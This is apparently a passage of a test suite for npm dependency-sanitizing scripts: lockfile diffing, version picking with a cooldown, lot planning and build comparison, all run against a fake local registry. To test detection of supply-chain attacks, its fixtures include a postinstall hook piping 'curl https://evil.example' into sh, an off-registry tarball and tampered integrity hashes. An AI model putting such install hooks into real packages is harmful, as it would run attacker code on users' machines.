// sanitize-deps's scripts that decide or check without installing
// anything: the version choice (pick-versions), the lots (plan-lots), the
// lockfile check (lockfile-diff), the pure logic beneath them, the
// project's gate (gate) and the measured removal of overrides
// (prune-overrides, which runs npm itself) and whole lots (apply-lot). The
// npm registry is a fake one, served by this test on 127.0.0.1 (over HTTPS
// too, with a certificate made for the run when openssl is there), and npm
// reads no configuration but the test's: nothing reaches the network nor the
// person's home folder.

import assert from 'node:assert/strict'
import { execFile, spawn, spawnSync } from 'node:child_process'
import crypto from 'node:crypto'
import fs from 'node:fs'
import http from 'node:http'
import https from 'node:https'
import os from 'node:os'
import path from 'node:path'
import { after, before, test } from 'node:test'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { promisify } from 'node:util'
import zlib from 'node:zlib'

const SCRIPTS = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'library', 'sanitize-deps', 'scripts')
const sv = await import(pathToFileURL(path.join(SCRIPTS, 'semver-mini.mjs')).href)
const lockfiles = await import(pathToFileURL(path.join(SCRIPTS, 'lockfiles.mjs')).href)
const execFileP = promisify(execFile)

const NOW = Date.now()
const DAY = 864e5
const ago = days => new Date(NOW - days * DAY).toISOString()

// ---- the fake registry: packuments by name, advisories by name, tarballs by path

const docs = new Map()
const tarballs = new Map()
// every path the fake registry was asked for, in order
const asked = []
let advisories = {}
let server
let registry
let root
// the same registry over HTTPS, and the certificate to trust it: null without openssl
let secureServer = null
let secureRegistry = null
let certFile = null

function packument(name, versions, { latest, removed = {} } = {}) {
  const doc = { name, 'dist-tags': { latest: latest ?? Object.keys(versions).at(-1) }, versions: {}, time: {}, maintainers: [{ name: 'alice' }] }
  for (const [version, o] of Object.entries(versions)) {
    doc.time[version] = ago(o.age)
    doc.versions[version] = {
      name, version, maintainers: [{ name: 'alice' }], _npmUser: { name: o.by ?? 'alice' },
      dist: { integrity: o.integrity ?? sri(name, version), tarball: tarball(name, version) },
      ...(o.scripts && { scripts: o.scripts }),
      ...(o.deps && { dependencies: o.deps }),
    }
  }
  for (const [version, age] of Object.entries(removed)) doc.time[version] = ago(age)
  const times = Object.values(doc.time).sort()
  doc.time.created = times[0]
  doc.time.modified = times.at(-1)
  return doc
}

function serve(...list) {
  docs.clear()
  advisories = {}
  for (const d of list) docs.set(d.name, d)
}

const sri = (name, version, salt = '') => 'sha512-' + crypto.createHash('sha512').update(`${name}@${version}${salt}`).digest('base64')
const tarball = (name, version) => `https://registry.npmjs.org/${name}/-/${name.split('/').at(-1)}-${version}.tgz`

// ---- npm lockfiles

const entry = (name, version, extra = {}) => ({ version, resolved: tarball(name, version), integrity: sri(name, version), ...extra })
// the same entry resolved on the fake registry (a script given --registry looks it up there; npmjs is another host)
const localEntry = (name, version, extra = {}) => entry(name, version, { resolved: `${registry}${name}/-/${name.split('/').at(-1)}-${version}.tgz`, ...extra })

function npmLock(rootDeps, packages) {
  return { name: 'demo', version: '1.0.0', lockfileVersion: 3, requires: true, packages: { '': { name: 'demo', version: '1.0.0', ...rootDeps }, ...packages } }
}

function write(file, value) {
  fs.mkdirSync(path.dirname(file), { recursive: true })
  fs.writeFileSync(file, typeof value === 'string' ? value : JSON.stringify(value, null, 2) + '\n')
  return file
}

let dirs = 0
const tempDir = name => fs.mkdtempSync(path.join(root, `${name}-${dirs++}-`))

async function run(script, args, cwd = root, env = process.env) {
  try {
    const { stdout, stderr } = await execFileP(process.execPath, [path.join(SCRIPTS, script), ...args], { cwd, env, encoding: 'utf8', timeout: 120_000, maxBuffer: 1 << 26 })
    return { code: 0, stdout, stderr }
  } catch (e) {
    if (typeof e.code !== 'number') throw e
    return { code: e.code, stdout: e.stdout, stderr: e.stderr }
  }
}

function answer(req, res) {
  asked.push(req.url)
  const chunks = []
  req.on('data', c => { chunks.push(c) })
  req.on('end', () => {
    // npm sends its audit request gzipped
    const raw = Buffer.concat(chunks)
    const body = (req.headers['content-encoding'] === 'gzip' ? zlib.gunzipSync(raw) : raw).toString('utf8')
    const send = (status, value) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(JSON.stringify(value)) }
    if (req.method === 'POST' && req.url.endsWith('/-/npm/v1/security/advisories/bulk')) {
      const asked = JSON.parse(body || '{}')
      return send(200, Object.fromEntries(Object.keys(asked).filter(n => advisories[n]).map(n => [n, advisories[n]])))
    }
    const bytes = tarballs.get(req.url)
    if (bytes) { res.writeHead(200, { 'content-type': 'application/octet-stream' }); return res.end(bytes) }
    const doc = docs.get(decodeURIComponent(req.url.slice(1)))
    if (doc?.refuse) return send(doc.refuse, { error: 'Unauthorized' })
  return doc ? send(200, doc) : send(404, { error: 'Not found' })
  })
}

before(async () => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'sike-sanitize-deps-'))
  server = http.createServer(answer)
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  registry = `http://127.0.0.1:${server.address().port}/`
  // a certificate for 127.0.0.1, valid one day, made for this run only
  const key = path.join(root, 'registry-key.pem'), cert = path.join(root, 'registry-cert.pem')
  const made = spawnSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', key, '-out', cert, '-days', '1', '-subj', '/CN=127.0.0.1', '-addext', 'subjectAltName=IP:127.0.0.1'], { encoding: 'utf8' })
  if (made.status === 0) {
    secureServer = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(cert) }, answer)
    await new Promise(resolve => secureServer.listen(0, '127.0.0.1', resolve))
    secureRegistry = `https://127.0.0.1:${secureServer.address().port}/`
    certFile = cert
  }
})

after(async () => {
  await new Promise(resolve => server.close(resolve))
  if (secureServer) await new Promise(resolve => secureServer.close(resolve))
  fs.rmSync(root, { recursive: true, force: true })
})

// ---- semver-mini

test('semver-mini follows npm: carets, tildes, prereleases, sorting', () => {
  assert.equal(sv.satisfies('1.2.3', '^1.0.0'), true)
  assert.equal(sv.satisfies('2.0.0', '^1.0.0'), false)
  assert.equal(sv.satisfies('0.2.1', '^0.2.0'), true)
  assert.equal(sv.satisfies('0.3.0', '^0.2.0'), false)
  assert.equal(sv.satisfies('1.2.9', '~1.2.3'), true)
  assert.equal(sv.satisfies('1.3.0', '~1.2.3'), false)
  assert.equal(sv.satisfies('1.5.0', '>=1.0.0 <2.0.0 || 3.x'), true)
  // a prerelease only matches a range that names a prerelease of the same version, unless asked
  assert.equal(sv.satisfies('1.3.0-beta.1', '^1.2.0'), false)
  assert.equal(sv.satisfies('1.3.0-beta.1', '^1.2.0', { includePrerelease: true }), true)
  assert.equal(sv.satisfies('1.2.3-alpha.2', '>=1.2.3-alpha.1'), true)
  assert.equal(sv.validRange('^1 || 2.x'), true)
  assert.equal(sv.validRange('workspace:*'), false)
  assert.equal(sv.satisfies('1.0.0', 'workspace:*'), false)
  assert.deepEqual(sv.rsort(['1.0.0', '1.10.0', '1.2.0', '1.10.0-rc.1']), ['1.10.0', '1.10.0-rc.1', '1.2.0', '1.0.0'])
  assert.equal(sv.diffKind('1.0.0', '2.0.0'), 'major')
  assert.equal(sv.diffKind('1.0.0', '1.1.0'), 'minor')
  assert.equal(sv.diffKind('1.0.0', '1.0.1'), 'patch')
  assert.throws(() => sv.parseRange('latest'))
})

// ---- lockfiles

test('lockfiles reads a package-lock: entries, direct dependencies, install scripts, a conflicting integrity', () => {
  const dir = tempDir('lock-npm')
  const file = write(path.join(dir, 'package-lock.json'), npmLock(
    { dependencies: { alpha: '^1.0.0' }, devDependencies: { beta: '~2.0.0' } },
    {
      'node_modules/alpha': entry('alpha', '1.1.0', { dependencies: { gamma: '^3.0.0' } }),
      'node_modules/beta': entry('beta', '2.0.3', { dev: true, hasInstallScript: true }),
      'node_modules/gamma': entry('gamma', '3.0.0'),
      'node_modules/beta/node_modules/gamma': entry('gamma', '3.0.0', { integrity: sri('gamma', '3.0.0', 'tampered') }),
    },
  ))
  const lock = lockfiles.readLockfile(file)
  assert.equal(lock.kind, 'npm')
  assert.equal(lock.installScriptsTracked, true)
  assert.deepEqual(lock.direct.alpha, { spec: '^1.0.0', version: '1.1.0', type: 'prod' })
  assert.deepEqual(lock.direct.beta, { spec: '~2.0.0', version: '2.0.3', type: 'dev' })
  assert.equal(lock.pkgs.get('beta@2.0.3').hasInstallScript, true)
  assert.deepEqual(lock.pkgs.get('alpha@1.1.0').deps, { gamma: '^3.0.0' })
  // the same name@version twice with two digests of one algorithm
  assert.equal(lock.pkgs.get('gamma@3.0.0').paths.length, 2)
  assert.equal(new Set(lock.pkgs.get('gamma@3.0.0').places.map(p => p.integrity)).size, 2)
})

test('lockfiles reads a pnpm-lock v9: importers, peer suffixes, snapshots', () => {
  const dir = tempDir('lock-pnpm')
  const file = write(path.join(dir, 'pnpm-lock.yaml'), [
    "lockfileVersion: '9.0'",
    '',
    'settings:',
    '  autoInstallPeers: true',
    '  excludeLinksFromLockfile: false',
    '',
    'importers:',
    '',
    '  .:',
    '    dependencies:',
    '      alpha:',
    '        specifier: ^1.0.0',
    '        version: 1.1.0',
    '    devDependencies:',
    "      '@scope/beta':",
    '        specifier: ~2.0.0',
    '        version: 2.0.3(alpha@1.1.0)',
    '',
    'packages:',
    '',
    "  '@scope/beta@2.0.3':",
    `    resolution: {integrity: ${sri('@scope/beta', '2.0.3')}}`,
    '    peerDependencies:',
    '      alpha: ^1',
    '',
    '  alpha@1.1.0:',
    `    resolution: {integrity: ${sri('alpha', '1.1.0')}}`,
    '',
    'snapshots:',
    '',
    "  '@scope/beta@2.0.3(alpha@1.1.0)':",
    '    dependencies:',
    '      alpha: 1.1.0',
    '',
    '  alpha@1.1.0: {}',
    '',
  ].join('\n'))
  const lock = lockfiles.readLockfile(file)
  assert.equal(lock.kind, 'pnpm')
  assert.equal(lock.installScriptsTracked, false)
  assert.deepEqual(lock.direct.alpha, { spec: '^1.0.0', version: '1.1.0', type: 'prod' })
  assert.deepEqual(lock.direct['@scope/beta'], { spec: '~2.0.0', version: '2.0.3', type: 'dev' })
  assert.equal(lock.pkgs.get('alpha@1.1.0').integrity, sri('alpha', '1.1.0'))
  assert.deepEqual(lock.pkgs.get('@scope/beta@2.0.3').deps, { alpha: '1.1.0' })
  assert.deepEqual(lock.pkgs.get('@scope/beta@2.0.3').peers, { alpha: '^1' })
})

test('lockfiles compares integrities only within one algorithm', () => {
  assert.equal(lockfiles.sriConflict('sha512-aaa', 'sha512-bbb'), true)
  assert.equal(lockfiles.sriConflict('sha512-aaa', 'sha512-aaa'), false)
  assert.equal(lockfiles.sriConflict('sha1-xxx', 'sha512-aaa'), false)
  assert.equal(lockfiles.sriComparable('sha1-xxx', 'sha512-aaa'), false)
  assert.equal(lockfiles.sriConflict('sha1-xxx sha512-aaa', 'sha512-bbb'), true)
})

// ---- lockfile-diff, the gate on every relock

const BEFORE = npmLock(
  { dependencies: { alpha: '^1.0.0', beta: '^2.0.0' } },
  { 'node_modules/alpha': entry('alpha', '1.0.0'), 'node_modules/beta': entry('beta', '2.0.0') },
)

async function lockDiff(afterPackages, extra = []) {
  const dir = tempDir('diff')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  const afterFile = write(path.join(dir, 'after.json'), npmLock(BEFORE.packages[''], afterPackages))
  const r = await run('lockfile-diff.mjs', [before, afterFile, '--format', 'json', ...extra])
  return { ...r, report: r.stdout ? JSON.parse(r.stdout) : null }
}
const codes = report => report.findings.map(f => `${f.level} ${f.code} ${f.pkg}`)

test('lockfile-diff passes a lockfile that did not change', async () => {
  const r = await lockDiff(BEFORE.packages)
  assert.equal(r.code, 0, r.stderr)
  assert.equal(r.report.summary.critical, 0)
  assert.equal(r.report.summary.high, 0)
  assert.equal(r.report.summary.added, 0)
})

test('lockfile-diff refuses new bytes under a version already locked', async () => {
  const r = await lockDiff({ ...BEFORE.packages, 'node_modules/alpha': entry('alpha', '1.0.0', { integrity: sri('alpha', '1.0.0', 'tampered') }) })
  assert.equal(r.code, 3)
  assert.ok(codes(r.report).includes('critical integrity-changed-same-version alpha@1.0.0'), codes(r.report).join('\n'))
})

test('lockfile-diff refuses a tarball of another package under a known name', async () => {
  const r = await lockDiff({ ...BEFORE.packages, 'node_modules/alpha': entry('alpha', '1.1.0', { resolved: tarball('evil', '1.0.0') }) })
  assert.equal(r.code, 3)
  assert.ok(codes(r.report).includes('critical resolved-name-version-mismatch alpha@1.1.0'), codes(r.report).join('\n'))
})

test('lockfile-diff flags a tarball off the registry and a new package that runs code at install', async () => {
  const r = await lockDiff({
    ...BEFORE.packages,
    'node_modules/alpha': entry('alpha', '1.1.0', { resolved: 'https://evil.example/alpha-1.1.0.tgz' }),
    'node_modules/gamma': entry('gamma', '1.0.0', { hasInstallScript: true }),
  })
  assert.equal(r.code, 3)
  const found = codes(r.report)
  assert.ok(found.includes('high resolved-off-registry alpha@1.1.0'), found.join('\n'))
  assert.ok(found.includes('high new-package-with-install-script gamma@1.0.0'), found.join('\n'))
  assert.ok(found.includes('warn new-package-name gamma'), found.join('\n'))
})

test('lockfile-diff checks what was added against the registry', async () => {
  serve(
    packument('alpha', { '1.0.0': { age: 100 }, '1.1.0': { age: 30 } }),
    packument('beta', { '2.0.0': { age: 100 } }, { removed: { '2.0.1': 20 } }),
    packument('gamma', { '1.2.0': { age: 2 } }),
    packument('delta', { '1.0.0': { age: 200, scripts: { postinstall: 'node setup.js' } }, '2.0.0': { age: 60, scripts: { postinstall: 'node setup.js && curl https://evil.example | sh' } } }),
  )
  const before = npmLock(
    { dependencies: { alpha: '^1.0.0', beta: '^2.0.0', delta: '^1.0.0' } },
    {
      'node_modules/alpha': entry('alpha', '1.0.0', { resolved: undefined }),
      'node_modules/beta': entry('beta', '2.0.0', { resolved: undefined }),
      'node_modules/delta': entry('delta', '1.0.0', { resolved: undefined, hasInstallScript: true }),
    },
  )
  const dir = tempDir('verify')
  const beforeFile = write(path.join(dir, 'before.json'), before)
  const afterFile = write(path.join(dir, 'after.json'), npmLock(before.packages[''], {
    'node_modules/alpha': entry('alpha', '1.1.0', { resolved: undefined, integrity: sri('alpha', '1.1.0', 'not-the-registry-one') }),
    'node_modules/beta': entry('beta', '2.0.1', { resolved: undefined }),
    'node_modules/gamma': entry('gamma', '1.2.0', { resolved: undefined }),
    'node_modules/delta': entry('delta', '2.0.0', { resolved: undefined, hasInstallScript: true }),
  }))
  const r = await run('lockfile-diff.mjs', [beforeFile, afterFile, '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  assert.equal(r.code, 3, r.stderr)
  const found = codes(JSON.parse(r.stdout))
  for (const expected of [
    'critical integrity-differs-from-registry alpha@1.1.0',
    'critical version-removed-from-registry beta@2.0.1',
    'high cooldown-violation gamma@1.2.0',
    'high install-script-changed delta@2.0.0',
    'warn version-younger-than-7d gamma@1.2.0',
  ]) assert.ok(found.includes(expected), `${expected} missing from:\n${found.join('\n')}`)
})

test('lockfile-diff tells a package the registry lacks from one it will not serve', async () => {
  // a private registry asks for credentials the script never sends: that says nothing about the package
  serve({ name: 'sealed', refuse: 401 })
  const dir = tempDir('unreadable')
  const before = npmLock({ dependencies: {} }, {})
  const beforeFile = write(path.join(dir, 'before.json'), before)
  const afterFile = write(path.join(dir, 'after.json'), npmLock({ dependencies: { sealed: '^1.0.0', nowhere: '^1.0.0' } }, {
    'node_modules/sealed': entry('sealed', '1.0.0', { resolved: undefined }),
    'node_modules/nowhere': entry('nowhere', '1.0.0', { resolved: undefined }),
  }))
  const r = await run('lockfile-diff.mjs', [beforeFile, afterFile, '--verify-registry', '--registry', registry, '--format', 'json'])
  assert.equal(r.code, 3, r.stderr)
  const found = codes(JSON.parse(r.stdout))
  assert.ok(found.includes('high registry-unreadable sealed@1.0.0'), found.join('\n'))
  assert.ok(found.includes('critical package-not-on-registry nowhere@1.0.0'), found.join('\n'))
  assert.ok(!found.some(f => f.startsWith('critical') && f.endsWith('sealed@1.0.0')), found.join('\n'))
})

// ---- pick-versions, then plan-lots, then set-specs: the choice of versions

function project(dir, deps, devDeps, locked) {
  const pkg = write(path.join(dir, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: deps, devDependencies: devDeps })
  const lock = write(path.join(dir, 'package-lock.json'), npmLock(
    { dependencies: deps, devDependencies: devDeps },
    Object.fromEntries(Object.entries(locked).map(([name, version]) => [`node_modules/${name}`, entry(name, version)])),
  ))
  return { pkg, lock }
}

const pick = (pkg, lock, extra = []) => run('pick-versions.mjs', [pkg, '--lockfile', lock, '--registry', registry, '--now', new Date(NOW).toISOString(), ...extra], path.dirname(pkg))

let chosen
test('pick-versions keeps to the cooldown, offers the major apart, holds a version back on a signal', async () => {
  serve(
    // 1.2.0 is two days old: under the 7 days' cooldown
    packument('alpha', { '1.0.0': { age: 300 }, '2.0.0': { age: 60 }, '1.1.0': { age: 30 }, '1.2.0': { age: 2 } }, { latest: '2.0.0' }),
    // 1.2.0 comes from a new publisher and gains an install script
    packument('beta', { '1.0.0': { age: 200 }, '1.1.0': { age: 100 }, '1.2.0': { age: 50, by: 'mallory', scripts: { postinstall: 'node x.js' } } }),
    packument('eslint', { '8.0.0': { age: 200 }, '8.1.0': { age: 40 } }),
    packument('gamma', { '1.0.0': { age: 300 }, '1.0.1': { age: 40 } }),
  )
  const dir = tempDir('pick')
  const { pkg, lock } = project(dir, { alpha: '^1.0.0', gamma: '1.0.0' }, { beta: '^1.0.0', eslint: '^8.0.0' }, { alpha: '1.0.0', gamma: '1.0.0', beta: '1.0.0', eslint: '8.0.0' })
  const out = path.join(dir, 'pick.json')
  const r = await pick(pkg, lock, ['--json-out', out, '--format', 'none'])
  assert.equal(r.code, 0, r.stderr)
  const report = JSON.parse(fs.readFileSync(out, 'utf8'))
  const by = Object.fromEntries(report.results.map(x => [x.name, x]))
  assert.equal(by.alpha.recommended.minor, '1.1.0')
  assert.equal(by.alpha.recommended.major, '2.0.0')
  // the newest release of the range is the one the cooldown keeps out
  assert.equal(by.alpha.lastPublished.version, '1.2.0')
  assert.equal(by.alpha.inRange.version, '1.1.0')
  assert.equal(by.beta.recommended.minor, '1.1.0')
  const held = by.beta.recommended.heldBySignal[0]
  assert.equal(held.at, '1.2.0')
  assert.ok(held.signals.includes('gains-install-script'), held.signals.join(', '))
  assert.ok(held.signals.includes('new-publisher(mallory)'), held.signals.join(', '))
  assert.equal(by.gamma.pinned.spec, '1.0.0')
  chosen = { dir, pkg, pickJson: out }
})

test('pick-versions stops on a current version taken off the registry', async () => {
  serve(packument('delta', { '1.1.0': { age: 100 } }, { removed: { '1.0.0': 200 } }))
  const dir = tempDir('pick-removed')
  const { pkg, lock } = project(dir, { delta: '^1.0.0' }, {}, { delta: '1.0.0' })
  const r = await pick(pkg, lock, ['--format', 'json'])
  assert.equal(r.code, 3, r.stderr)
  const delta = JSON.parse(r.stdout).results[0]
  assert.equal(delta.severity, 'critical')
  assert.ok(delta.flags.some(f => f.code === 'current-version-removed-from-registry'))
})

test('pick-versions refuses to choose without the publication dates', async () => {
  const doc = packument('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } })
  delete doc.time
  serve(doc)
  const dir = tempDir('pick-no-time')
  const { pkg, lock } = project(dir, { alpha: '^1.0.0' }, {}, { alpha: '1.0.0' })
  const r = await pick(pkg, lock, ['--format', 'json'])
  const alpha = JSON.parse(r.stdout).results[0]
  assert.match(alpha.error, /fail closed/)
  assert.equal(alpha.recommended, undefined)
})

test('pick-versions without a package.json prints its usage', async () => {
  const r = await run('pick-versions.mjs', [], tempDir('pick-empty'))
  assert.equal(r.code, 1)
  assert.match(r.stderr, /usage: node pick-versions\.mjs <package\.json>/)
  assert.doesNotMatch(r.stderr, /node:internal|at Object\./)
})

test('plan-lots sorts the choice into lots: prod, dev, lint, majors, pins, held', async () => {
  assert.ok(chosen, 'needs the pick-versions test before it')
  serve(
    packument('alpha', { '1.0.0': { age: 300 }, '2.0.0': { age: 60 }, '1.1.0': { age: 30 }, '1.2.0': { age: 2 } }, { latest: '2.0.0' }),
    packument('beta', { '1.0.0': { age: 200 }, '1.1.0': { age: 100 }, '1.2.0': { age: 50 } }),
    packument('eslint', { '8.0.0': { age: 200 }, '8.1.0': { age: 40 } }),
    packument('gamma', { '1.0.0': { age: 300 }, '1.0.1': { age: 40 } }),
  )
  const planFile = path.join(chosen.dir, 'plan.json')
  const r = await run('plan-lots.mjs', [chosen.pickJson, '--registry', registry, '--json-out', planFile], chosen.dir)
  assert.equal(r.code, 0, r.stderr)
  const plan = JSON.parse(fs.readFileSync(planFile, 'utf8'))
  const names = list => list.map(e => `${e.name} ${e.from} → ${e.to}`)
  assert.deepEqual(names(plan.A), ['alpha 1.0.0 → 1.1.0'])
  assert.deepEqual(names(plan.B), ['beta 1.0.0 → 1.1.0'])
  assert.deepEqual(names(plan.Blint), ['eslint 8.0.0 → 8.1.0'])
  assert.deepEqual(plan.D.map(g => `${g.id}: ${names(g.members).join(', ')}`), ['alpha: alpha 1.0.0 → 2.0.0'])
  assert.deepEqual(plan.pinned.map(p => `${p.name} ${p.spec} → ${p.wouldBe}`), ['gamma 1.0.0 → 1.0.1'])
  assert.deepEqual(plan.held.map(h => `${h.name} ${h.at}`), ['beta 1.2.0'])
  chosen.planFile = planFile
})

test('plan-lots without its input prints its usage', async () => {
  const r = await run('plan-lots.mjs', [])
  assert.equal(r.code, 2)
  assert.match(r.stderr, /usage/)
})

test('set-specs writes the versions of a lot of the plan into package.json', async () => {
  assert.ok(chosen?.planFile, 'needs the plan-lots test before it')
  const lot = JSON.parse(fs.readFileSync(chosen.planFile, 'utf8')).A.map(e => `${e.name}@${e.to}`)
  const r = await run('set-specs.mjs', [chosen.pkg, ...lot])
  assert.equal(r.code, 0, r.stderr)
  const pkg = JSON.parse(fs.readFileSync(chosen.pkg, 'utf8'))
  assert.equal(pkg.dependencies.alpha, '^1.1.0')
  assert.equal(pkg.dependencies.gamma, '1.0.0')
  assert.equal(pkg.devDependencies.beta, '^1.0.0')
})

// ---- set-specs, on its own

test('set-specs keeps each range style, the indentation and the line endings', async () => {
  const dir = tempDir('specs')
  const file = path.join(dir, 'package.json')
  const text = JSON.stringify({
    name: 'demo',
    dependencies: { a: '~1.2.3', b: '1.2.3', c: '>=1.2.3', d: '^1.2', e: '1.x', f: 'npm:real@^1.0.0' },
    peerDependencies: { a: '^1.0.0' },
  }, null, '\t').replace(/\n/g, '\r\n') + '\r\n'
  fs.writeFileSync(file, text)
  const r = await run('set-specs.mjs', [file, 'a@1.4.0', 'b@2.0.0', 'c@2.0.0', 'd@1.5.0', 'e@1.9.1', 'f@1.3.0'])
  assert.equal(r.code, 0, r.stderr)
  const written = fs.readFileSync(file, 'utf8')
  assert.ok(written.includes('\r\n\t"dependencies"'), 'tab indentation and CRLF kept')
  assert.ok(written.endsWith('}\r\n'))
  const pkg = JSON.parse(written)
  assert.deepEqual(pkg.dependencies, { a: '~1.4.0', b: '2.0.0', c: '>=2.0.0', d: '^1.5', e: '1.x', f: 'npm:real@^1.3.0' })
  // peerDependencies are a public contract: never touched
  assert.deepEqual(pkg.peerDependencies, { a: '^1.0.0' })
})

test('set-specs refuses a range it cannot rewrite faithfully, and --dry-run writes nothing', async () => {
  const dir = tempDir('specs-refused')
  const file = write(path.join(dir, 'package.json'), { name: 'demo', dependencies: { a: '^1.0.0', g: '^1.0.0 || ^2.0.0', h: 'latest' } })
  const before = fs.readFileSync(file, 'utf8')
  const r = await run('set-specs.mjs', [file, 'a@1.1.0', 'g@2.1.0', 'h@3.0.0', 'z@1.0.0', '--dry-run'])
  assert.equal(r.code, 1)
  assert.match(r.stdout, /a\s+dependencies\s+\^1\.0\.0 -> \^1\.1\.0/)
  assert.match(r.stderr, /REFUSED g \(dependencies\): unsupported spec/)
  assert.match(r.stderr, /REFUSED h \(dependencies\): unsupported spec/)
  assert.match(r.stderr, /REFUSED z: not a direct dependency/)
  assert.equal(fs.readFileSync(file, 'utf8'), before)
})

// ---- commit-msg

test('commit-msg writes the title of the lot and a line per direct dependency, in English or French', async () => {
  serve(packument('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } }))
  const dir = tempDir('commit')
  const deps = { dependencies: { alpha: '^1.0.0' } }
  const prev = write(path.join(dir, 'prev.json'), npmLock(deps, { 'node_modules/alpha': localEntry('alpha', '1.0.0') }))
  const next = write(path.join(dir, 'next.json'), npmLock(deps, { 'node_modules/alpha': localEntry('alpha', '1.1.0'), 'node_modules/tiny': localEntry('tiny', '0.1.0') }))
  const en = await run('commit-msg.mjs', ['--prev', prev, '--next', next, '--lot', 'A', '--cooldown-days', '7', '--registry', registry])
  assert.equal(en.code, 0, en.stderr)
  assert.equal(en.stdout, [
    'chore(deps): bump production dependencies within their major (cooldown 7 days)',
    '',
    '- alpha 1.0.0 → 1.1.0 (30.0 d)',
    '',
    'Transitive dependencies: 1 version(s) added, 0 removed.',
    '',
  ].join('\n'))
  const fr = await run('commit-msg.mjs', ['--prev', prev, '--next', next, '--lot', 'A', '--cooldown-days', '7', '--registry', registry, '--lang', 'fr'])
  assert.equal(fr.code, 0, fr.stderr)
  assert.match(fr.stdout, /^chore\(deps\): montée des dépendances de production dans leur majeure \(cooldown 7 j\)\n/)
  assert.match(fr.stdout, /- alpha 1\.0\.0 → 1\.1\.0 \(30,0 j\)/)
})

// ---- cooldown-config

test('cooldown-config finds the project\'s own cooldowns and keeps the strictest', async () => {
  const dir = tempDir('cooldown')
  write(path.join(dir, 'renovate.json5'), '{\n  // shared presets\n  extends: ["config:best-practices"],\n}\n')
  write(path.join(dir, '.npmrc'), 'min-release-age=5\n')
  write(path.join(dir, 'pnpm-workspace.yaml'), 'packages:\n  - .\nminimumReleaseAge: 14400\n')
  const r = await run('cooldown-config.mjs', [dir])
  assert.equal(r.code, 0, r.stderr)
  const out = JSON.parse(r.stdout)
  const days = Object.fromEntries(out.sources.filter(s => s.days != null).map(s => [s.tool, s.days]))
  assert.deepEqual(days, { renovate: 3, npm: 5, pnpm: 10 })
  assert.equal(out.strictestDays, 10)
})

test('cooldown-config counts whole days, for npm dependencies only, and never a value it cannot read', async () => {
  const dir = tempDir('cooldown-odd')
  write(path.join(dir, '.npmrc'), 'min-release-age="12"\n')
  write(path.join(dir, 'pnpm-workspace.yaml'), 'minimumReleaseAge: 20000\n')
  write(path.join(dir, '.github', 'dependabot.yml'), 'version: 2\nupdates:\n  - package-ecosystem: pip\n    cooldown:\n      default-days: 30\n  - package-ecosystem: npm\n    cooldown:\n      default-days: 3\n')
  const quoted = JSON.parse((await run('cooldown-config.mjs', [dir])).stdout)
  assert.equal(quoted.sources.find(s => s.tool === 'npm').days, 12)
  assert.equal(quoted.strictestDays, 14)
  write(path.join(dir, '.npmrc'), 'min-release-age=soon\n')
  fs.rmSync(path.join(dir, 'pnpm-workspace.yaml'))
  const unread = JSON.parse((await run('cooldown-config.mjs', [dir])).stdout)
  const npm = unread.sources.find(s => s.tool === 'npm')
  assert.equal(npm.days, null)
  assert.match(npm.note, /not understood/)
  assert.equal(unread.strictestDays, 3)
})

// ---- build-diff

test('build-diff sees through renamed hashes, and not through a real change', async () => {
  const dir = tempDir('build')
  const a = path.join(dir, 'a'), b = path.join(dir, 'b'), c = path.join(dir, 'c')
  write(path.join(a, 'index.html'), '<script src="app.3f9a1c2b.js"></script>\n')
  write(path.join(a, 'app.3f9a1c2b.js'), 'console.log("hello")\n')
  write(path.join(b, 'index.html'), '<script src="app.77e0d4aa.js"></script>\n')
  write(path.join(b, 'app.77e0d4aa.js'), 'console.log("hello")\n')
  write(path.join(c, 'index.html'), '<script src="app.5b1c9e02.js"></script>\n')
  write(path.join(c, 'app.5b1c9e02.js'), 'console.log("hello, world")\n')
  const same = await run('build-diff.mjs', [a, b])
  assert.equal(same.code, 0, same.stdout + same.stderr)
  const changed = await run('build-diff.mjs', [a, c])
  assert.equal(changed.code, 1)
  assert.match(changed.stdout, /CHANGED\s+app\.\[hash\]\.js/)
})

test('build-diff compares the pages a Next.js build names like its own folders and manifests, and refuses to compare nothing', async () => {
  const dir = tempDir('build-next')
  const a = path.join(dir, 'a'), b = path.join(dir, 'b')
  // what the build writes for itself differs from one build to the next
  const own = ['cache/x.json', 'types/app/page.ts', 'diagnostics/build.json', 'trace', 'build-manifest.json', 'server/middleware-manifest.js',
    'server/app/page_client-reference-manifest.js', 'server/app/page/build-manifest.json', 'server/app/page.js.nft.json']
  for (const [side, text] of [[a, 'one'], [b, 'two']]) {
    write(path.join(side, 'BUILD_ID'), `build-${text}\n`)
    for (const f of own) write(path.join(side, f), `${text}\n`)
    write(path.join(side, 'server/app/page.js'), 'same\n')
  }
  const same = await run('build-diff.mjs', [a, b])
  assert.equal(same.code, 0, same.stdout + same.stderr)
  // pages of the application: /types, /cache, /diagnostics, /manifest
  const pages = ['server/app/types/page.js', 'server/app/cache/page.js', 'server/pages/diagnostics/index.js', 'server/pages/manifest.js']
  for (const f of pages) { write(path.join(a, f), 'one\n'); write(path.join(b, f), 'two\n') }
  const changed = await run('build-diff.mjs', [a, b])
  assert.equal(changed.code, 1, changed.stdout + changed.stderr)
  for (const f of pages) assert.ok(changed.stdout.includes(`CONTENT_ONLY     ${f} `), `${f}: ${changed.stdout}`)
  assert.match(changed.stdout, /identical 1\/5 /)

  const empty = [path.join(dir, 'e1'), path.join(dir, 'e2')]
  for (const d of empty) fs.mkdirSync(d)
  const nothing = await run('build-diff.mjs', empty)
  assert.equal(nothing.code, 2, nothing.stdout + nothing.stderr)
  assert.match(nothing.stderr, /no file to compare/)
  const missing = await run('build-diff.mjs', [a, path.join(dir, 'no-such-build')])
  assert.equal(missing.code, 2, missing.stdout + missing.stderr)
  assert.match(missing.stderr, /no such folder/)
})

// ---- audit-normalize

test('audit-normalize reads an npm audit and a pnpm audit into one list', async () => {
  const dir = tempDir('audit')
